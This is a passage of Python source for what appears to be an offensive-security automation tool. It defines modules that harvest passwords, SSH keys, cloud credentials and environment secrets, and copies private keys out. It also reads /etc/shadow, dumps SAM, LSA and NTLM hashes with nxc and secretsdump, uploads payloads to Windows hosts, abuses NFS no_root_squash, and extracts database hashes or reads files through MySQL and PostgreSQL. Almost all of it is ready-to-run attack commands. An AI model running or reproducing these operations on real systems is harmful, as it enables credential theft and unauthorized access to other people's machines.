            ("bash", "capsh --print 2>/dev/null | head -10 >> {tmp}"),
            cl("Seccomp|NoNewPrivs|cap_"),
        ]),
        op("Hostname", "escalation_container_escape_hostname.txt", [
            seed_l(),
            ("bash", "hostname >> {tmp}"),
            ("bash", "cat /etc/hostname 2>/dev/null >> {tmp}"),
            cl("[a-f0-9]{8,}"),
        ]),
        op("Escape Hint", "escalation_container_escape_hint.txt", [
            seed_l(),
            ("bash", "for d in /host /mnt /media /var/lib/docker; do [ -d \"$d\" ] && echo \"mount $d\"; done >> {tmp}"),
            ("bash", "ls -la /var/run/ 2>/dev/null | grep -E 'docker|lxd|containerd' >> {tmp}"),
            cl("mount|docker|lxd"),
        ]),
    ])

cap("escalation.password-harvest", "PASSWORD HARVEST",
    "Harvest credentials from configs, history and dotfiles",
    "R1", "low", LOCAL + [{"key": "path", "type": "path", "required": False, "default": "/home"}], [
        op("Config Sweep", "escalation_password_harvest_configs.txt", [
            seed_l(),
            ("bash", "grep -rliE 'password|passwd|secret' {path} 2>/dev/null | head -40 >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Env Files", "escalation_password_harvest_env.txt", [
            seed_l(),
            ("bash", "find {path} -maxdepth 4 -name '.env*' -type f 2>/dev/null | head -20 >> {tmp}"),
            ("bash", "find {path} -maxdepth 4 -name '.env*' -type f 2>/dev/null | head -5 | xargs -r grep -hE '=.+' >> {tmp}"),
            cl("="),
        ]),
        op("History Files", "escalation_password_harvest_history.txt", [
            seed_l(),
            ("bash", "find {path} -maxdepth 4 -name '.*history' -type f 2>/dev/null >> {tmp}"),
            ("bash", "find {path} -maxdepth 4 -name '.*history' -type f 2>/dev/null | xargs -r grep -hiE 'pass|mysql|ssh|sudo -' >> {tmp}"),
            cl("pass|ssh|mysql"),
        ]),
        op("Ssh Configs", "escalation_password_harvest_ssh.txt", [
            seed_l(),
            ("bash", "find {path} -maxdepth 5 -path '*/.ssh/*' -type f 2>/dev/null >> {tmp}"),
            cl("id_rsa|config|authorized"),
        ]),
        op("Shadow Read", "escalation_password_harvest_shadow.txt", [
            seed_l(),
            ("bash", "head -20 /etc/shadow 2>/dev/null >> {tmp}"),
            cl("\\$[0-9a-z]\\$"),
        ]),
        op("Cloud Keys", "escalation_password_harvest_cloud.txt", [
            seed_l(),
            ("bash", "find {path} -maxdepth 5 \\( -path '*/.aws/*' -o -path '*/.azure/*' -o -path '*/.config/gcloud/*' -o -path '*/.kube/*' \\) -type f 2>/dev/null >> {tmp}"),
            cl("credentials|config"),
        ]),
        op("Netrc", "escalation_password_harvest_netrc.txt", [
            seed_l(),
            ("bash", "find {path} -maxdepth 4 -name '.netrc' -o -maxdepth 4 -name '.git-credentials' 2>/dev/null >> {tmp}"),
            ("bash", "find {path} -maxdepth 4 -name '.netrc' -o -maxdepth 4 -name '.git-credentials' 2>/dev/null | xargs -r cat >> {tmp}"),
            cl("machine|https"),
        ]),
        op("Db Configs", "escalation_password_harvest_dbconf.txt", [
            seed_l(),
            ("bash", "grep -rhliE 'db_pass|DB_PASSWORD|mysql:' /etc /opt /var/www {path} 2>/dev/null | head -20 >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Wp Config", "escalation_password_harvest_wp.txt", [
            seed_l(),
            ("bash", "find /var/www {path} -maxdepth 5 -name 'wp-config.php' -o -maxdepth 5 -name 'configuration.php' 2>/dev/null >> {tmp}"),
            ("bash", "find /var/www {path} -maxdepth 5 -name 'wp-config.php' 2>/dev/null | head -3 | xargs -r grep -hE \"DB_|SECRET\" >> {tmp}"),
            cl("DB_|SECRET"),
        ]),
        op("History Sudo", "escalation_password_harvest_sudohistory.txt", [
            seed_l(),
            ("bash", "find {path} -name '.*history' 2>/dev/null | xargs -r grep -hE 'echo .*sudo|sudo -S' | head -20 >> {tmp}"),
            cl("sudo"),
        ]),
        op("Backup Configs", "escalation_password_harvest_backups.txt", [
            seed_l(),
            ("bash", "find {path} /etc -maxdepth 4 \\( -name '*.bak' -o -name '*.old' -o -name '*.orig' \\) -type f 2>/dev/null | head -30 >> {tmp}"),
            cl("^/"),
        ]),
        op("Artifact Bundle", "escalation_password_harvest_bundle.txt", [
            seed_l(),
            ("bash", "grep -rhiE 'pass(word)?[[:space:]]*[:=][[:space:]]*[^[:space:]]+' {path} 2>/dev/null | head -60 > {artifacts}/creds.txt 2>/dev/null"),
            ("bash", "cat {artifacts}/creds.txt >> {tmp} 2>/dev/null"),
            ("bash", "sha256sum {artifacts}/creds.txt >> {tmp} 2>/dev/null"),
            cl("pass|^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/creds.txt", "txt")),
    ])

cap("escalation.ssh-key-harvest", "SSH KEY HARVEST",
    "Locate SSH private keys and prove key based access",
    "R1", "low", LOCAL + [{"key": "path", "type": "path", "required": False, "default": "/home"},
                           {"key": "rhost", "type": "text", "required": False}], [
        op("Key Sweep", "escalation_ssh_key_harvest_keys.txt", [
            seed_l(),
            ("bash", "find {path} /root -maxdepth 5 \\( -name 'id_rsa' -o -name 'id_ed25519' -o -name 'id_ecdsa' -o -name '*.pem' \\) -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Key Perms", "escalation_ssh_key_harvest_perms.txt", [
            seed_l(),
            ("bash", "find {path} /root -maxdepth 5 -name 'id_*' -type f 2>/dev/null | xargs -r stat -c '%a %U %n' >> {tmp}"),
            cl("^[0-7]{3,4} "),
        ]),
        op("Key Format", "escalation_ssh_key_harvest_format.txt", [
            seed_l(),
            ("bash", "find {path} /root -maxdepth 5 -name 'id_*' -type f 2>/dev/null | xargs -r file >> {tmp}"),
            cl("PEM|OpenSSH|private"),
        ]),
        op("Authorized Keys", "escalation_ssh_key_harvest_authorized.txt", [
            seed_l(),
            ("bash", "find {path} /root -maxdepth 5 -name 'authorized_keys' 2>/dev/null >> {tmp}"),
            ("bash", "find {path} /root -maxdepth 5 -name 'authorized_keys' 2>/dev/null | xargs -r cat >> {tmp}"),
            cl("ssh-rsa|ssh-ed25519"),
        ]),
        op("Known Hosts", "escalation_ssh_key_harvest_known.txt", [
            seed_l(),
            ("bash", "find {path} /root -maxdepth 5 -name 'known_hosts' 2>/dev/null | xargs -r cut -d' ' -f1 >> {tmp}"),
            cl("\\."),
        ]),
        op("Ssh Config", "escalation_ssh_key_harvest_config.txt", [
            seed_l(),
            ("bash", "find {path} /root -maxdepth 5 -name 'config' -path '*/.ssh/*' 2>/dev/null | xargs -r cat >> {tmp}"),
            cl("Host|IdentityFile"),
        ]),
        op("Encrypted Detect", "escalation_ssh_key_harvest_encrypted.txt", [
            seed_l(),
            ("bash", "find {path} /root -maxdepth 5 -name 'id_*' -type f 2>/dev/null | xargs -r grep -l ENCRYPTED >> {tmp}"),
            cl("^/"),
        ]),
        op("Fingerprint", "escalation_ssh_key_harvest_fingerprint.txt", [
            seed_l(),
            ("bash", "find {path} /root -maxdepth 5 -name 'id_rsa' -type f 2>/dev/null | head -3 | xargs -r -n1 ssh-keygen -lf >> {tmp}"),
            cl("SHA256|MD5"),
        ]),
        op("Agent Sockets", "escalation_ssh_key_harvest_agent.txt", [
            seed_l(),
            ("bash", "grep -i ssh /proc/net/unix 2>/dev/null >> {tmp}"),
            ("bash", "echo \"SSH_AUTH_SOCK=$SSH_AUTH_SOCK\" >> {tmp}"),
            cl("ssh"),
        ]),
        op("Key Auth Probe", "escalation_ssh_key_harvest_probe.txt", [
            seed_l(),
            ("bash", "k=$(find {path} /root -maxdepth 5 -name 'id_rsa' -type f 2>/dev/null | head -1); [ -n \"$k\" ] && ssh -i \"$k\" -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=8 '{rhost}' id 2>&1 >> {tmp}"),
            cl("uid=|Permission denied"),
        ]),
        op("Key Copy Out", "escalation_ssh_key_harvest_copy.txt", [
            seed_l(),
            ("bash", "k=$(find {path} /root -maxdepth 5 -name 'id_rsa' -type f 2>/dev/null | head -1); [ -n \"$k\" ] && cp \"$k\" {artifacts}/harvested_id_rsa && chmod 600 {artifacts}/harvested_id_rsa"),
            ("bash", "sha256sum {artifacts}/harvested_id_rsa >> {tmp} 2>/dev/null"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/harvested_id_rsa", "key")),
    ])

cap("escalation.windows-service-hijack", "WINDOWS SERVICE HIJACK",
    "Enumerate and abuse weakly configured Windows services",
    "R2", "medium", RHOST_PAY, [
        op("Service Enum", "escalation_windows_service_hijack_enum.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'sc query state= all' >> {tmp} 2>&1"),
            cl("SERVICE_NAME|RUNNING"),
        ]),
        op("Unquoted Path", "escalation_windows_service_hijack_unquoted.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'wmic service get name,displayname,pathname,startmode' >> {tmp} 2>&1"),
            cl("[A-Za-z]:\\\\"),
        ]),
        op("Writable Paths", "escalation_windows_service_hijack_writable.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'icacls \"C:\\\\Program Files\"' >> {tmp} 2>&1"),
            cl("Everyone|Users|F"),
        ]),
        op("Service Perms", "escalation_windows_service_hijack_perms.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M service_perms >> {tmp} 2>&1"),
            cl("SERVICE|permission|SUCCESS"),
        ]),
        op("Always Install", "escalation_windows_service_hijack_aie.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'reg query HKLM\\\\SOFTWARE\\\\Policies\\\\Microsoft\\\\Windows\\\\Installer /v AlwaysInstallElevated' >> {tmp} 2>&1"),
            cl("0x1|AlwaysInstallElevated"),
        ]),
        op("Autologon", "escalation_windows_service_hijack_autologon.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'reg query \"HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Winlogon\"' >> {tmp} 2>&1"),
            cl("DefaultUserName|DefaultPassword"),
        ]),
        op("Local Admins", "escalation_windows_service_hijack_admins.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'net localgroup administrators' >> {tmp} 2>&1"),
            cl("administrator|SUCCESS"),
        ]),
        op("Logged On", "escalation_windows_service_hijack_loggedon.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'query user' >> {tmp} 2>&1"),
            cl("USERNAME|SESSIONNAME"),
        ]),
        op("Payload Upload", "escalation_windows_service_hijack_upload.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --put-file '{payload}' '\\\\Windows\\\\Temp\\\\ts.exe' >> {tmp} 2>&1"),
            cl("SUCCESS|uploaded"),
        ], hint="exe"),
        op("Service Exec", "escalation_windows_service_hijack_exec.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'whoami /priv' >> {tmp} 2>&1"),
            cl("SeImpersonate|SeDebug|whoami"),
        ]),
        op("Winrm Query", "escalation_windows_service_hijack_winrm.txt", [
            seed_r(),
            ("nxc", "nxc winrm '{rhost}' -u '{username}' -p '{password}' -x 'sc query spooler' >> {tmp} 2>&1"),
            cl("RUNNING|SUCCESS"),
        ]),
        op("Disk Tcb", "escalation_windows_service_hijack_disk.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'fsutil fsinfo drives' >> {tmp} 2>&1"),
            cl("Drives|SUCCESS"),
        ]),
    ])

cap("escalation.token-impersonation", "TOKEN IMPERSONATION",
    "Abuse Windows tokens and domain privileges",
    "R3", "medium", RHOST_CRED + [{"key": "domain", "type": "domain", "required": False}], [
        op("Privileges", "escalation_token_impersonation_privs.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'whoami /priv' >> {tmp} 2>&1"),
            cl("SeImpersonate|SeAssignPrimaryToken|SeDebug"),
        ], success="SeImpersonate"),
        op("Groups", "escalation_token_impersonation_groups.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -x 'whoami /groups' >> {tmp} 2>&1"),
            cl("Administrators|SYSTEM|Mandatory"),
        ]),
        op("God Potato", "escalation_token_impersonation_potato.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M printnightmare >> {tmp} 2>&1"),
            cl("VULNERABLE|printnightmare"),
        ]),
        op("Credential Dump", "escalation_token_impersonation_dump.txt", [
            seed_r(),
            ("secretsdump.py", "timeout 120 secretsdump.py '{username}':'{password}'@'{rhost}' >> {tmp} 2>&1"),
            cl("NTLM|:500:"),
        ], timeout_class="long"),
        op("Sam Dump", "escalation_token_impersonation_sam.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --sam >> {tmp} 2>&1"),
            cl("NTLM|RID"),
        ]),
        op("Lsa Dump", "escalation_token_impersonation_lsa.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --lsa >> {tmp} 2>&1"),
            cl("LSA|NTLM|default"),
        ]),
        op("Shares", "escalation_token_impersonation_shares.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --shares >> {tmp} 2>&1"),
            cl("READ|WRITE"),
        ]),
        op("Sessions", "escalation_token_impersonation_sessions.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --sessions >> {tmp} 2>&1"),
            cl("\\\\|SUCCESS"),
        ]),
        op("Logged On Users", "escalation_token_impersonation_loggedon.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --loggedon-users >> {tmp} 2>&1"),
            cl("USERNAME|SUCCESS"),
        ]),
        op("Sid Brute", "escalation_token_impersonation_sid.txt", [
            seed_r(),
            ("lookupsid.py", "timeout 90 lookupsid.py '{username}':'{password}'@'{rhost}' >> {tmp} 2>&1"),
            cl("Sid|Domain"),
        ], timeout_class="long"),
        op("Machine Account", "escalation_token_impersonation_machine.txt", [
            seed_r(),
            ("addcomputer.py", "timeout 60 addcomputer.py -computer-name TSPC -computer-pass P@ssw0rd123 '{domain}/{username}:{password}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("successfully added|error"),
        ], timeout_class="long"),
        op("Admin Check", "escalation_token_impersonation_admin.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("Pwn3d|SUCCESS"),
        ], success="Pwn3d"),
    ])

cap("escalation.writable-file-abuse", "WRITABLE FILE ABUSE",
    "Find writable sensitive files that grant escalation",
    "R1", "low", LOCAL, [
        op("Writable Etc", "escalation_writable_file_abuse_etc.txt", [
            seed_l(),
            ("bash", "find /etc -maxdepth 2 -writable -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], success="writable"),
        op("Writable Root Dirs", "escalation_writable_file_abuse_dirs.txt", [
            seed_l(),
            ("bash", "find / -maxdepth 3 -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|dev|run|tmp)' >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Passwd Perms", "escalation_writable_file_abuse_passwd.txt", [
            seed_l(),
            ("bash", "ls -la /etc/passwd /etc/shadow /etc/group /etc/sudoers 2>/dev/null >> {tmp}"),
            cl("passwd|shadow|sudoers"),
        ]),
        op("World Writable", "escalation_writable_file_abuse_world.txt", [
            seed_l(),
            ("bash", "find /etc /opt /usr/local /var/www -maxdepth 4 -type f -perm -0002 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Group Writable Root", "escalation_writable_file_abuse_group.txt", [
            seed_l(),
            ("bash", "find /etc /usr/local -maxdepth 4 -type f -perm -0020 -user root 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Sudoers Writable", "escalation_writable_file_abuse_sudoers.txt", [
            seed_l(),
            ("bash", "find /etc/sudoers.d -writable 2>/dev/null >> {tmp}"),
            ("bash", "ls -la /etc/sudoers.d/ 2>/dev/null >> {tmp}"),
            cl("sudoers|rw"),
        ]),
        op("Motd Hook", "escalation_writable_file_abuse_motd.txt", [
            seed_l(),
            ("bash", "ls -la /etc/update-motd.d/ 2>/dev/null >> {tmp}"),
            ("bash", "find /etc/update-motd.d -writable 2>/dev/null >> {tmp}"),
            cl("update-motd|rw"),
        ]),
        op("Profile Dirs", "escalation_writable_file_abuse_profile.txt", [
            seed_l(),
            ("bash", "find /etc/profile.d -writable 2>/dev/null >> {tmp}"),
            ("bash", "ls -la /etc/profile.d/ 2>/dev/null >> {tmp}"),
            cl("profile.d|rw"),
        ]),
        op("Pam Files", "escalation_writable_file_abuse_pam.txt", [
            seed_l(),
            ("bash", "find /etc/pam.d -writable 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Writable Libs", "escalation_writable_file_abuse_libs.txt", [
            seed_l(),
            ("bash", "find /usr/lib /lib -maxdepth 3 -writable -type f 2>/dev/null | head -30 >> {tmp}"),
            cl("^/"),
        ]),
        op("Proof Write", "escalation_writable_file_abuse_proof.txt", [
            seed_l(),
            ("bash", "d=$(find /etc -maxdepth 1 -writable -type d 2>/dev/null | head -1); [ -n \"$d\" ] && echo \"writable-dir $d\" >> {tmp}"),
            ("bash", "for f in /etc/passwd /etc/hosts /etc/crontab; do [ -w \"$f\" ] && echo \"writable-file $f\"; done >> {tmp}"),
            cl("writable-"),
        ], success="writable-"),
        op("Sticky Dirs", "escalation_writable_file_abuse_sticky.txt", [
            seed_l(),
            ("bash", "find / -maxdepth 2 -type d -perm -1000 -perm -0002 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
    ])

cap("escalation.environment-leak", "ENVIRONMENT LEAK",
    "Leak secrets from environment, proc and shell state",
    "R0", "silent", LOCAL + [{"key": "pid", "type": "text", "required": False, "default": "1"}], [
        op("Env Dump", "escalation_environment_leak_env.txt", [
            seed_l(),
            ("bash", "env 2>/dev/null | sort >> {tmp}"),
            cl("="),
        ]),
        op("Secret Filter", "escalation_environment_leak_secrets.txt", [
            seed_l(),
            ("bash", "env 2>/dev/null | grep -iE 'key|token|secret|pass|cred|aws|api' >> {tmp}"),
            cl("KEY|TOKEN|SECRET|PASS"),
        ], success="TOKEN|SECRET|PASS"),
        op("Proc Environ", "escalation_environment_leak_procenv.txt", [
            seed_l(),
            ("bash", "tr '\\0' '\\n' < /proc/{pid}/environ 2>/dev/null >> {tmp}"),
            cl("="),
        ]),
        op("Proc Cmdline", "escalation_environment_leak_cmdline.txt", [
            seed_l(),
            ("bash", "tr '\\0' ' ' < /proc/{pid}/cmdline 2>/dev/null >> {tmp}"),
            ("bash", "echo >> {tmp}"),
            cl("."),
        ]),
        op("All Proc Env", "escalation_environment_leak_allproc.txt", [
            seed_l(),
            ("bash", "for p in /proc/[0-9]*; do tr '\\0' '\\n' < \"$p/environ\" 2>/dev/null | grep -iE 'pass|key|token'; done | sort -u | head -40 >> {tmp}"),
            cl("PASS|KEY|TOKEN"),
        ]),
        op("Shell Rc", "escalation_environment_leak_shellrc.txt", [
            seed_l(),
            ("bash", "grep -hE 'export' ~/.bashrc ~/.profile /etc/profile 2>/dev/null | head -30 >> {tmp}"),
            cl("export"),
        ]),
        op("Netrc", "escalation_environment_leak_netrc.txt", [
            seed_l(),
            ("bash", "cat ~/.netrc ~/.git-credentials 2>/dev/null >> {tmp}"),
            cl("machine|https"),
        ]),
        op("Aws Config", "escalation_environment_leak_aws.txt", [
            seed_l(),
            ("bash", "cat ~/.aws/credentials ~/.aws/config 2>/dev/null >> {tmp}"),
            cl("aws_|region"),
        ]),
        op("Kube Config", "escalation_environment_leak_kube.txt", [
            seed_l(),
            ("bash", "cat ~/.kube/config 2>/dev/null | head -40 >> {tmp}"),
            cl("server:|token"),
        ]),
        op("Mount Hints", "escalation_environment_leak_mounts.txt", [
            seed_l(),
            ("bash", "grep -iE 'secret|cred|token' /proc/mounts 2>/dev/null >> {tmp}"),
            ("bash", "ls -la /run/secrets/ 2>/dev/null >> {tmp}"),
            cl("secret|token"),
        ]),
        op("Env Artifact", "escalation_environment_leak_artifact.txt", [
            seed_l(),
            ("bash", "env 2>/dev/null | grep -iE 'key|token|secret|pass' > {artifacts}/env_secrets.txt 2>/dev/null"),
            ("bash", "cat {artifacts}/env_secrets.txt >> {tmp} 2>/dev/null"),
            cl("="),
        ], artifact=("{artifacts}/env_secrets.txt", "txt")),
    ])

cap("escalation.nfs-squash", "NFS SQUASH",
    "Exploit NFS exports with no_root_squash",
    "R2", "low", RHOST + [{"key": "lhost", "type": "text", "required": False}], [
        op("Export Enum", "escalation_nfs_squash_exports.txt", [
            seed_r(),
            ("showmount", "timeout 30 showmount -e '{rhost}' >> {tmp} 2>&1"),
            cl("^/"),
        ]),
        op("Mount List", "escalation_nfs_squash_mounts.txt", [
            seed_r(),
            ("showmount", "timeout 30 showmount -a '{rhost}' >> {tmp} 2>&1"),
            cl("@|^/"),
        ]),
        op("Rpc Services", "escalation_nfs_squash_rpc.txt", [
            seed_r(),
            ("rpcinfo", "timeout 20 rpcinfo -p '{rhost}' >> {tmp} 2>&1"),
            cl("nfs|mountd|portmapper"),
        ]),
        op("Nfs Nmap", "escalation_nfs_squash_nmap.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -p 111,2049 --script nfs-showmount,nfs-ls '{rhost}' >> {tmp} 2>&1"),
            cl("nfs|Mount"),
        ]),
        op("Mount Attempt", "escalation_nfs_squash_mount.txt", [
            seed_r(),
            ("bash", "mkdir -p /tmp/tsmnt 2>/dev/null; e=$(showmount -e '{rhost}' 2>/dev/null | awk 'NR==2{print $1}'); [ -n \"$e\" ] && timeout 20 mount -t nfs '{rhost}':\"$e\" /tmp/tsmnt 2>&1 >> {tmp}"),
            cl("mounted|denied|error"),
        ]),
        op("Mounted Listing", "escalation_nfs_squash_listing.txt", [
            seed_r(),
            ("bash", "ls -la /tmp/tsmnt 2>/dev/null | head -20 >> {tmp}"),
            cl("^[d-]"),
        ]),
        op("Root Squash Test", "escalation_nfs_squash_test.txt", [
            seed_r(),
            ("bash", "if [ -w /tmp/tsmnt ]; then echo 'writable mount'; id > /tmp/tsmnt/.tsproof 2>/dev/null && ls -la /tmp/tsmnt/.tsproof; fi >> {tmp}"),
            cl("writable|tsproof"),
        ], success="writable"),
        op("Ownership Proof", "escalation_nfs_squash_owner.txt", [
            seed_r(),
            ("bash", "ls -la /tmp/tsmnt/.tsproof 2>/dev/null >> {tmp}"),
            ("bash", "stat -c '%U %a %n' /tmp/tsmnt 2>/dev/null >> {tmp}"),
            cl("root|^[a-z]+ [0-7]"),
        ], success="root"),
        op("Squash Check", "escalation_nfs_squash_squash.txt", [
            seed_r(),
            ("bash", "grep -E 'no_root_squash|no_all_squash' /etc/exports 2>/dev/null >> {tmp}"),
            cl("squash"),
        ]),
        op("Unmount", "escalation_nfs_squash_umount.txt", [
            seed_r(),
            ("bash", "timeout 15 umount /tmp/tsmnt 2>&1 >> {tmp}"),
            cl("umount|not mounted"),
        ]),
        op("Local Exports", "escalation_nfs_squash_local.txt", [
            seed_r(),
            ("bash", "cat /etc/exports 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Mount Ver", "escalation_nfs_squash_ver.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -sV -p 2049 '{rhost}' >> {tmp} 2>&1"),
            cl("nfs"),
        ]),
    ])

cap("escalation.smb-share-privilege", "SMB SHARE PRIVILEGE",
    "Map writable shares and pull sensitive files",
    "R2", "medium", RHOST_CRED, [
        op("Share Enum", "escalation_smb_share_privilege_enum.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --shares >> {tmp} 2>&1"),
            cl("READ|WRITE|Share"),
        ]),
        op("Smbmap", "escalation_smb_share_privilege_smbmap.txt", [
            seed_r(),
            ("smbmap", "timeout 45 smbmap -H '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("READ|WRITE"),
        ]),
        op("Null Session", "escalation_smb_share_privilege_null.txt", [
            seed_r(),
            ("smbclient", "timeout 30 smbclient -L '//{rhost}/' -N >> {tmp} 2>&1"),
            cl("Sharename|Disk"),
        ]),
        op("Writable Shares", "escalation_smb_share_privilege_writable.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' --shares >> {tmp} 2>&1"),
            cl("WRITE"),
        ], success="WRITE"),
        op("Share Contents", "escalation_smb_share_privilege_contents.txt", [
            seed_r(),
            ("smbclient", "timeout 40 smbclient '//{rhost}/C$' -U '{username}%{password}' -c 'ls' >> {tmp} 2>&1"),
            cl("^  [A-Za-z]"),
        ]),
        op("Sensitive Hunt", "escalation_smb_share_privilege_sensitive.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M spider_plus >> {tmp} 2>&1"),
            cl("pass|cred|secret|xml"),
        ]),
        op("File Pull", "escalation_smb_share_privilege_pull.txt", [
            seed_r(),
            ("smbclient", "timeout 40 smbclient '//{rhost}/C$' -U '{username}%{password}' -c 'get Windows/win.ini /tmp/ts_win.ini' >> {tmp} 2>&1"),
            cl("getting|complete"),
        ]),
        op("Recursive", "escalation_smb_share_privilege_recurse.txt", [
            seed_r(),
            ("smbclient", "timeout 60 smbclient '//{rhost}/C$' -U '{username}%{password}' -c 'recurse ON; ls Windows/Temp' >> {tmp} 2>&1"),
            cl("^  "),
        ]),
        op("Enum4linux", "escalation_smb_share_privilege_enum4linux.txt", [
            seed_r(),
            ("enum4linux-ng", "timeout 90 enum4linux-ng -S '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl("Share|READ"),
        ], timeout_class="long"),
        op("Writable Test", "escalation_smb_share_privilege_test.txt", [
            seed_r(),
            ("bash", "printf 'ts' > /tmp/ts_smb.txt; timeout 30 smbclient '//{rhost}/C$' -U '{username}%{password}' -c 'put /tmp/ts_smb.txt ts_smb.txt' >> {tmp} 2>&1"),
            cl("putting|complete"),
        ], success="complete"),
        op("Drive Map", "escalation_smb_share_privilege_drive.txt", [
            seed_r(),
            ("smbmap", "timeout 45 smbmap -H '{rhost}' -u '{username}' -p '{password}' -r >> {tmp} 2>&1"),
            cl("\\|READ"),
        ]),
        op("Script Sweep", "escalation_smb_share_privilege_scripts.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -p 445 --script smb-enum-shares,smb-enum-users '{rhost}' >> {tmp} 2>&1"),
            cl("Sharename|account"),
        ]),
    ])

cap("escalation.database-cred-exfil", "DATABASE CRED EXFIL",
    "Abuse database access for file read and hash extraction",
    "R2", "low", [{"key": "db-host", "type": "text", "required": False, "default": "127.0.0.1"},
                  {"key": "db-user", "type": "text", "required": False, "default": "root"},
                  {"key": "db-pass", "type": "password", "required": False}], [
        op("Mysql Probe", "escalation_database_cred_exfil_mysql.txt", [
            ("printf", "printf 'db=%s user=%s\\n' '{db-host}' '{db-user}' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select version();' 2>&1 >> {tmp}"),
            cl("^[0-9]|ERROR"),
        ]),
        op("Mysql Dbs", "escalation_database_cred_exfil_mysqldbs.txt", [
            ("printf", "printf 'dbs\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'show databases;' 2>&1 >> {tmp}"),
            cl("Database|information_schema"),
        ]),
        op("Mysql Hashes", "escalation_database_cred_exfil_mysqlhash.txt", [
            ("printf", "printf 'hashes\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select user,authentication_string from mysql.user;' 2>&1 >> {tmp}"),
            cl("\\$A\\$|\\*[0-9A-F]{20,}"),
        ], success="\\$A\\$"),
        op("Mysql Fileread", "escalation_database_cred_exfil_mysqlread.txt", [
            ("printf", "printf 'read\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'select load_file(\"/etc/passwd\");' 2>&1 >> {tmp}"),
            cl("root:x:"),
        ], success="root:x:"),
        op("Mysql Secure", "escalation_database_cred_exfil_mysqlsecure.txt", [
            ("printf", "printf 'secure\\n' > {tmp}"),
            ("bash", "timeout 15 mysql -h '{db-host}' -u '{db-user}' -p'{db-pass}' -e 'show variables like \"secure_file_priv\";' 2>&1 >> {tmp}"),
            cl("secure_file_priv"),
        ]),
        op("Postgres Probe", "escalation_database_cred_exfil_pg.txt", [
            ("printf", "printf 'pg\\n' > {tmp}"),
            ("bash", "PGPASSWORD='{db-pass}' timeout 15 psql -h '{db-host}' -U '{db-user}' -c 'select version();' 2>&1 >> {tmp}"),
            cl("PostgreSQL|ERROR"),
        ]),
        op("Postgres Roles", "escalation_database_cred_exfil_pgroles.txt", [
            ("printf", "printf 'roles\\n' > {tmp}"),
            ("bash", "PGPASSWORD='{db-pass}' timeout 15 psql -h '{db-host}' -U '{db-user}' -c '\\\\du' 2>&1 >> {tmp}"),
            cl("Superuser|Create"),
        ]),
        op("Postgres Read", "escalation_database_cred_exfil_pgread.txt", [
            ("printf", "printf 'pgread\\n' > {tmp}"),
            ("bash", "PGPASSWORD='{db-pass}' timeout 15 psql -h '{db-host}' -U '{db-user}' -c 'copy (select pg_read_file(''/etc/passwd'')) to stdout;' 2>&1 >> {tmp}"),
            cl("root:x:"),
        ]),
